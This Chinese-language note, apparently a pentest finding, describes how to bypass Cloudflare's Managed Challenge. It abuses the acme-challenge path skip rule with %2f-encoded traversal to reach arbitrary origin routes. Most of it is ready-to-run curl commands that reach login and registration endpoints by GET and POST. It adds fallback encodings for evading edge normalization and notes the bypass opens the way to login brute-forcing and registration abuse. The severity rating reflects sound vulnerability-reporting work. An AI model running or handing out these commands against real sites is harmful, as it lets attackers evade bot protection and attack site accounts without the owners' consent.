# Cloudflare Managed Challenge：acme-challenge 前缀 skip + %2f 编码穿越绕过

## 原理
1. CF 为 Let's Encrypt HTTP-01 验证，通常对 `/.well-known/acme-challenge/` 前缀配了 challenge skip（WAF 跳过/放行规则）。
2. 源站 nginx 会把 URL 中的 `%2f` 解码为 `/` 并归一化 `..`。
3. 于是 `/.well-known/acme-challenge/..%2f..%2f<真实路由>` 在 CF 侧匹配到「acme 前缀」而免挑战，到源站后归一化成 `/<真实路由>`。
⇒ 任意应用路由（含登录/注册的 GET 与 POST）都可跳过 CF Managed Challenge 直达应用层。

## 前置
- 目标主机裸访问返回 `403` + `cf-mitigated: challenge`（Managed Challenge）。
- 同 zone 对 acme-challenge 前缀有放行/skip。
- 必须直连：`curl --noproxy '*'`；必须加 `--path-as-is`，否则客户端会先归一化掉 `..`。

## 步骤
```bash
H='https://<host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 阴性对照：真实路由默认被挑战
curl -sS -k --noproxy '*' -A "$UA" -D - "$H/sso/register" -o /dev/null
#  期望 403, cf-mitigated: challenge, content-length ~5.6KB（Just a moment...）

# 1) 编码穿越绕过（GET）
curl -sS -k --noproxy '*' --path-as-is -A "$UA" -D - \
  "$H/.well-known/acme-challenge/..%2f..%2fsso%2fregister" -o r.html
#  期望 200 + 真实注册页（title/表单）

# 2) 登录页（同样拿到 csrfToken）
curl -sS -k --noproxy '*' --path-as-is -A "$UA" \
  "$H/.well-known/acme-challenge/..%2f..%2fsso%2flogin" -o l.html
#  期望 200 + 真实登录表单 action=/sso/login/do

# 3) POST 同样到达应用层（绕过的不仅是 GET）
curl -sS -k --noproxy '*' --path-as-is -A "$UA" -D - -o /dev/null -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' --data '' \
  "$H/.well-known/acme-challenge/..%2f..%2fsso%2flogin%2fdo"
#  期望 200 小体积应用回执，无 cf-mitigated 头

# 4) 同 zone 换主机验证是站点级配置
curl -sS -k --noproxy '*' --path-as-is -A "$UA" -D - \
  "https://www.<root>/.well-known/acme-challenge/..%2f..%2f" -o /dev/null
```

## 判据
- 同一路径「裸访问 403 + cf-mitigated: challenge」→「穿越后 200 + 真实应用响应（无 cf-mitigated）」。
- POST 能拿到应用层回执（非挑战页）；说明绕过可用于真实的登录/注册提交，同时绕过限速/反自动化前置门。

## 常见失败原因
- 忘了 `--path-as-is`：curl/浏览器先归一化，实际发出去的是真实路径 → 仍 403。
- 只对 `/.well-known/acme-challenge/` 配了精确路径放行而非**前缀** → 穿越不成立（404/403）。
- CF 侧在边缘就归一化 `%2f`（400/404）→ 换 `%252f`（双重编码）、`..%5c`、`%2e%2e%2f` 变体再试。
- 前缀 skip 可能按主机/zone 配置：同 zone 的其他主机需单独验证（本例某子域同法全 403，说明不跨主机复用）。
- 穿越深度：在 `/.well-known/acme-challenge/` 下，用 `..%2f` 两次即回到根，再拼目标路由；层数变化时相应增减 `..%2f`。

## 定级建议
绕过的是边缘反自动化门禁，本身不直接拿到凭据/数据；若后续在免挑战通道上完成登录爆破/注册滥用，可提级。中危。